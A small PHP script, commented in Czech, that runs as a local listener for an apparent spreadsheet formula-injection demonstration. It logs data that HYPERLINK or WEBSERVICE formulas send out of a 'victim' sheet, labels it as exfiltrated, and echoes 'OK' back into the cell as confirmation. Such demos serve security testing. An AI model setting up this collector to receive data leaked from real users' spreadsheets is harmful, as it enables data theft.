<?php

declare(strict_types=1);

// Router pro vestavěný server PHP (php -S 127.0.0.1:8000 tools/listener.php).
// Každý příchozí požadavek je důkaz, že HYPERLINK (po kliknutí) nebo WEBSERVICE (po Enable Content)
// odeslal data z tabulky oběti ven. Požadavek vypíše na terminál a odpoví "OK", takže se "OK"
// objeví i v buňce WEBSERVICE — vizuální potvrzení, že fetch proběhl.

$time = date('H:i:s');
$data = $_GET['d'] ?? '(bez parametru d)';

// Pod `php -S` není konstanta STDERR definovaná, zápis jde přes wrapper php://stderr.
file_put_contents('php://stderr', sprintf(
    "[%s] %s %s\n    -> EXFILTROVANÁ DATA: %s\n",
    $time,
    $_SERVER['REQUEST_METHOD'],
    $_SERVER['REQUEST_URI'],
    $data,
));

header('Content-Type: text/plain; charset=utf-8');
echo 'OK';
